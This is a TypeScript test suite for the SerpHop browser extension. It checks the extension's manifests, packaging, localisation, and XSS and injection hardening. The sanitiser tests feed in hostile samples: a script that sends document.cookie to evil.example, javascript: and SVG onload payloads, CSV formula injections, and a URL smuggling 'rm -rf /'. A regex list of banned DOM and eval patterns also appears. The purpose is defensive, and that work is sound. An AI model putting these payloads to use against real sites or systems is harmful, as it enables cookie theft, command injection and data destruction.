import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { describe, it } from "node:test";
import { fileURLToPath } from "node:url";
import {
  buildCurlSnippet,
  escapeCsvCell,
  escapeMarkdownCell,
} from "../src/analyzers/report-exporter.js";
import {
  createSocialFallbackSvgDataUri,
  el,
  sanitizeImageSrc,
  sanitizeLinkHref,
} from "../src/shared/dom-safe.js";
import { getIsotLinks, t } from "../src/shared/i18n.js";
import { isChromiumSidePanelRuntime } from "../src/ui/app.js";

const testDir = path.dirname(fileURLToPath(import.meta.url));
// Works whether executed from `dist-tests/test/amo-compliance.test.js` or `test/amo-compliance.test.ts`
const rootDir = fs.existsSync(path.join(testDir, "..", "package.json"))
  ? path.resolve(testDir, "..")
  : path.resolve(testDir, "..", "..");

function walkFiles(dir: string): string[] {
  const results: string[] = [];
  for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
    const full = path.join(dir, entry.name);
    if (entry.isDirectory()) {
      results.push(...walkFiles(full));
    } else {
      results.push(full);
    }
  }
  return results;
}

function listZipPaths(zipPath: string): string[] {
  const buf = fs.readFileSync(zipPath);
  let eocd = -1;
  for (let i = buf.length - 22; i >= Math.max(0, buf.length - 65557); i--) {
    if (buf.readUInt32LE(i) === 0x06054b50) {
      const commentLen = buf.readUInt16LE(i + 20);
      if (i + 22 + commentLen === buf.length) {
        eocd = i;
        break;
      }
    }
  }
  assert.ok(eocd >= 0, `Valid EOCD header required in ${zipPath}`);
  const count = buf.readUInt16LE(eocd + 10);
  let ptr = buf.readUInt32LE(eocd + 16);
  const paths: string[] = [];
  for (let i = 0; i < count; i++) {
    assert.equal(buf.readUInt32LE(ptr), 0x02014b50);
    const nameLen = buf.readUInt16LE(ptr + 28);
    const extraLen = buf.readUInt16LE(ptr + 30);
    const commentLen = buf.readUInt16LE(ptr + 32);
    paths.push(buf.subarray(ptr + 46, ptr + 46 + nameLen).toString("utf8"));
    ptr += 46 + nameLen + extraLen + commentLen;
  }
  return paths;
}

describe("Mozilla AMO 2026 & Chrome MV3 Strict Static Compliance & XSS Hardening", () => {
  it("validates dual-target manifests, store name <= 45 chars, and exact PNG icon IHDR headers", () => {
    const enMsg = JSON.parse(
      fs.readFileSync(path.join(rootDir, "public", "_locales", "en", "messages.json"), "utf8")
    );
    const zhMsg = JSON.parse(
      fs.readFileSync(path.join(rootDir, "public", "_locales", "zh_CN", "messages.json"), "utf8")
    );

    assert.equal(enMsg.extensionName.message, "SerpHop: Technical SEO & Redirect Tracer");
    assert.ok(enMsg.extensionName.message.length <= 45);
    assert.equal(zhMsg.extensionName.message, "SerpHop 搜跃：技术 SEO 审计与 HTTP 跳转追踪");
    assert.ok(zhMsg.extensionName.message.length <= 45);

    const ffManifest = JSON.parse(
      fs.readFileSync(path.join(rootDir, "dist-firefox", "manifest.json"), "utf8")
    );
    assert.equal(ffManifest.manifest_version, 3);
    assert.equal(ffManifest.browser_specific_settings.gecko.id, "serphop@isot.si");
    assert.equal(ffManifest.browser_specific_settings.gecko.strict_min_version, "140.0");
    assert.deepEqual(
      ffManifest.browser_specific_settings.gecko.data_collection_permissions.required,
      ["none"]
    );
    assert.equal(ffManifest.browser_specific_settings.gecko_android.strict_min_version, "142.0");
    assert.deepEqual(ffManifest.background, { scripts: ["background.js"], type: "module" });
    assert.equal(ffManifest.sidebar_action.default_panel, "panel.html");
    assert.equal(ffManifest.sidebar_action.open_at_install, false);

    const crManifest = JSON.parse(
      fs.readFileSync(path.join(rootDir, "dist-chromium", "manifest.json"), "utf8")
    );
    assert.equal(crManifest.manifest_version, 3);
    assert.equal(crManifest.browser_specific_settings, undefined);
    assert.equal(crManifest.sidebar_action, undefined);
    assert.equal(crManifest.minimum_chrome_version, "116");
    assert.deepEqual(crManifest.background, { service_worker: "background.js", type: "module" });
    assert.ok(crManifest.permissions.includes("sidePanel"));
    assert.equal(crManifest.side_panel.default_path, "panel.html");

    // Zero prohibited permissions in either target
    for (const m of [ffManifest, crManifest]) {
      for (const banned of ["downloads", "cookies", "history", "webRequestBlocking"]) {
        assert.equal(m.permissions.includes(banned), false, `Must not request ${banned}`);
      }
    }

    // Check PNG magic signature & exact pixel dimensions (16, 32, 48, 128)
    for (const size of [16, 32, 48, 128]) {
      const pngBuf = fs.readFileSync(
        path.join(rootDir, "dist-firefox", "icons", `icon-${size}.png`)
      );
      assert.deepEqual(
        Array.from(pngBuf.subarray(0, 8)),
        [137, 80, 78, 71, 13, 10, 26, 10],
        `PNG magic bytes for icon-${size}.png`
      );
      assert.equal(pngBuf.subarray(12, 16).toString("ascii"), "IHDR");
      assert.equal(pngBuf.readUInt32BE(16), size);
      assert.equal(pngBuf.readUInt32BE(20), size);
    }
  });

  it("enforces zero eval, new Function, innerHTML, outerHTML, insertAdjacentHTML, document.write, inline scripts, and remote assets", () => {
    const dirsToScan = [
      path.join(rootDir, "src"),
      path.join(rootDir, "public"),
      path.join(rootDir, "dist-firefox"),
      path.join(rootDir, "dist-chromium"),
    ];

    const codeBans = [
      /\beval\s*\(/,
      /\bnew\s+Function\s*\(/,
      /\bset(?:Timeout|Interval)\s*\(\s*["'`]/,
      /\.innerHTML\s*=/,
      /\.outerHTML\s*=/,
      /\binsertAdjacentHTML\s*\(/,
      /\bdocument\.write(?:ln)?\s*\(/,
    ];

    for (const dir of dirsToScan) {
      for (const file of walkFiles(dir)) {
        const ext = path.extname(file).toLowerCase();
        const text = fs.readFileSync(file, "utf8");
        if (ext === ".ts" || ext === ".js") {
          for (const re of codeBans) {
            assert.equal(re.test(text), false, `Banned pattern ${re} in ${file}`);
          }
        } else if (ext === ".html") {
          assert.equal(/<script(?![^>]*\bsrc=)[^>]*>/i.test(text), false, `No inline <script> in ${file}`);
          assert.equal(/\son[a-z]+\s*=/i.test(text), false, `No inline event handler in ${file}`);
          // Zero remote asset loads on non-<a> tags; external <a> links strictly restricted to isot.si/serphop/*
          assert.equal(/<(?!a\b)[a-z0-9-]+\b[^>]*\b(?:src|href)\s*=\s*["']https?:\/\//i.test(text), false, `No remote asset load in ${file}`);
          const extAnchors = text.match(/<a\b[^>]*\bhref\s*=\s*["']https?:\/\/[^"']+["'][^>]*>/gi) ?? [];
          for (const tag of extAnchors) {
            const hrefMatch = tag.match(/\bhref\s*=\s*["'](https?:\/\/[^"']+)["']/i);
            const href = hrefMatch?.[1] ?? "";
            assert.match(
              href,
              /^https:\/\/isot\.si\/(?:zh\/)?serphop\/(?:privacy\/)?$/,
              `Unexpected external anchor href "${href}" in ${file}`
            );
            assert.match(tag, /\btarget\s*=\s*["']_blank["']/i, `Missing target="_blank" in ${file}`);
            assert.match(tag, /\brel\s*=\s*["']noopener noreferrer["']/i, `Missing rel="noopener noreferrer" in ${file}`);
          }
          assert.ok(text.includes('<meta name="color-scheme" content="light dark">'));
        } else if (ext === ".css") {
          assert.equal(/@import\s+["']https?:\/\/|url\(\s*["']?https?:\/\//i.test(text), false);
          assert.ok(text.includes("color-scheme: light dark"));
        }
      }
    }
  });

  it("neutralizes XSS, javascript: URIs, CSV formula injection, and shell injection in exporters", () => {
    assert.equal(sanitizeLinkHref("javascript:alert(document.cookie)"), null);
    assert.equal(sanitizeLinkHref("data:text/html,<script>alert(1)</script>"), null);
    assert.equal(sanitizeLinkHref("https://isot.si/serphop/"), "https://isot.si/serphop/");

    assert.equal(sanitizeImageSrc("javascript:alert(1)"), null);
    assert.equal(sanitizeImageSrc("data:image/png;base64,AAAA"), null);
    assert.equal(
      sanitizeImageSrc("data:image/svg+xml;utf8,<svg onload=alert(1)></svg>"),
      null,
      "Untrusted webpage SVG data URIs must be strictly rejected by sanitizeImageSrc"
    );
    assert.equal(
      sanitizeImageSrc("data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+PC9zdmc+"),
      null
    );
    assert.ok(createSocialFallbackSvgDataUri("No Image").startsWith("data:image/svg+xml;utf8,"));
    assert.equal(
      sanitizeImageSrc("/og-banner.png", "https://example.com/blog"),
      "https://example.com/og-banner.png"
    );

    const xssMeta = `<img src=x onerror="alert(1)"> | <script>evil()</script>\nNextLine`;
    const safeMd = escapeMarkdownCell(xssMeta);
    assert.equal(safeMd.includes("<script>"), false);
    assert.equal(safeMd.includes("<img"), false);
    assert.ok(safeMd.includes("&lt;img"));
    assert.ok(safeMd.includes("\\|"));

    // CSV Formula Injection prevention
    assert.equal(escapeCsvCell("=CMD|' /C calc'!A0"), "'=CMD|' /C calc'!A0");
    assert.equal(escapeCsvCell("+SUM(A1:A2)"), "'+SUM(A1:A2)");
    assert.equal(escapeCsvCell("@evil"), "'@evil");

    // Shell single-quote & newline injection prevention in curl -IL
    const maliciousUrl = "https://example.com/a' && rm -rf / #\nwhoami";
    const curl = buildCurlSnippet(maliciousUrl);
    assert.equal(curl.includes("\n"), false);
    assert.ok(curl.includes("'\\''"));

    // Verify dom-safe el() renders untrusted XSS strings strictly via createTextNode and rejects inline on* attrs
    const mockNodes: Array<{ type: string; value: string }> = [];
    const mockDoc = {
      createElement(tag: string) {
        const attrs = new Map<string, string>();
        return {
          tagName: tag.toUpperCase(),
          className: "",
          style: {},
          dataset: {},
          setAttribute(k: string, v: string) {
            attrs.set(k, v);
          },
          getAttribute(k: string) {
            return attrs.get(k) ?? null;
          },
          addEventListener() {},
          appendChild(child: { type: string; value: string }) {
            mockNodes.push(child);
          },
        };
      },
      createTextNode(txt: string) {
        return { type: "text", value: txt };
      },
    } as unknown as Document;

    const xssPayload = `<script>fetch('https://evil.example/?c='+document.cookie)</script>`;
    el("div", { className: "safe" }, [xssPayload], mockDoc);
    assert.equal(mockNodes.length, 1);
    assert.equal(mockNodes[0]!.type, "text");
    assert.equal(mockNodes[0]!.value, xssPayload);

    assert.throws(
      () => el("button", { attrs: { onclick: "alert(1)" } }, ["Click"], mockDoc),
      /inline event attribute/i
    );
  });

  it("verifies packaged .xpi, -source.zip, and -chromium.zip deliverables exist and are clean", () => {
    const pkg = JSON.parse(fs.readFileSync(path.join(rootDir, "package.json"), "utf8"));
    const ver = pkg.version;
    const extOut = path.join(rootDir, "dist-extension");

    const xpiPath = path.join(extOut, `serphop-firefox-${ver}.xpi`);
    const srcZipPath = path.join(extOut, `serphop-firefox-${ver}-source.zip`);
    const crZipPath = path.join(extOut, `serphop-chromium-${ver}.zip`);

    assert.ok(fs.existsSync(xpiPath) && fs.statSync(xpiPath).size > 5000);
    assert.ok(fs.existsSync(srcZipPath) && fs.statSync(srcZipPath).size > 10000);
    assert.ok(fs.existsSync(crZipPath) && fs.statSync(crZipPath).size > 5000);

    const xpiEntries = listZipPaths(xpiPath);
    assert.ok(xpiEntries.includes("manifest.json"));
    assert.ok(xpiEntries.includes("background.js"));
    assert.ok(xpiEntries.includes("content-probe.js"));
    assert.ok(xpiEntries.includes("popup.html"));
    assert.ok(xpiEntries.includes("panel.html"));
    assert.ok(xpiEntries.includes("icons/icon-128.png"));

    const srcEntries = listZipPaths(srcZipPath);
    assert.ok(srcEntries.includes("package.json"));
    assert.ok(srcEntries.includes("tsconfig.json"));
    assert.ok(srcEntries.includes("AMO-REVIEWER-NOTES.md"));
    assert.ok(srcEntries.includes("CHROMEWEBSTORE.md"));
    assert.ok(srcEntries.includes("README.md"));
    assert.ok(srcEntries.includes("README.zh-CN.md"));
    assert.ok(srcEntries.includes("scripts/build-extension.mjs"));
    assert.ok(srcEntries.includes("src/shared/dom-safe.ts"));
    assert.equal(
      srcEntries.some((e) => e.startsWith("node_modules/") || e.startsWith("dist-")),
      false,
      "Source ZIP must exclude node_modules and dist* folders"
    );
  });

  it("enforces bilingual isot.si/serphop + Privacy links and Chrome Side Panel vs Firefox Sidebar terminology", () => {
    assert.deepEqual(getIsotLinks("en"), {
      home: "https://isot.si/serphop/",
      privacy: "https://isot.si/serphop/privacy/",
    });
    assert.deepEqual(getIsotLinks("zh-CN"), {
      home: "https://isot.si/zh/serphop/",
      privacy: "https://isot.si/zh/serphop/privacy/",
    });
    assert.equal(t("en", "footerPrivacy"), "Privacy");
    assert.equal(t("zh-CN", "footerPrivacy"), "隐私");
    assert.equal(t("en", "pinSidebar"), "Sidebar");
    assert.equal(t("en", "pinSidePanel"), "Side Panel");
    assert.equal(t("zh-CN", "pinSidebar"), "固定侧栏");
    assert.equal(t("zh-CN", "pinSidePanel"), "固定侧栏");

    assert.equal(
      isChromiumSidePanelRuntime({ chrome: { sidePanel: { open: () => Promise.resolve() } } }),
      true
    );
    assert.equal(
      isChromiumSidePanelRuntime({
        browser: { sidebarAction: { open: () => Promise.resolve() } },
        chrome: { sidePanel: { open: () => Promise.resolve() } },
      }),
      false
    );
    assert.equal(isChromiumSidePanelRuntime({}), false);

    // Chromium static HTML uses Side Panel; Firefox preserves Sidebar; both include home + privacy links
    const crPopup = fs.readFileSync(path.join(rootDir, "dist-chromium", "popup.html"), "utf8");
    const crPanel = fs.readFileSync(path.join(rootDir, "dist-chromium", "panel.html"), "utf8");
    const ffPopup = fs.readFileSync(path.join(rootDir, "dist-firefox", "popup.html"), "utf8");
    const ffPanel = fs.readFileSync(path.join(rootDir, "dist-firefox", "panel.html"), "utf8");

    assert.ok(crPopup.includes(">Side Panel</button>"));
    assert.equal(crPopup.includes(">Sidebar</button>"), false);
    assert.ok(crPanel.includes("<title>SerpHop Side Panel —"));
    assert.equal(crPanel.includes("<title>SerpHop Sidebar"), false);

    assert.ok(ffPopup.includes(">Sidebar</button>"));
    assert.ok(ffPanel.includes("<title>SerpHop Sidebar —"));

    for (const html of [crPopup, crPanel, ffPopup, ffPanel]) {
      assert.ok(html.includes('id="footer-home-link"'));
      assert.ok(html.includes('href="https://isot.si/serphop/"'));
      assert.ok(html.includes('id="footer-privacy-link"'));
      assert.ok(html.includes('href="https://isot.si/serphop/privacy/"'));
    }
  });
});
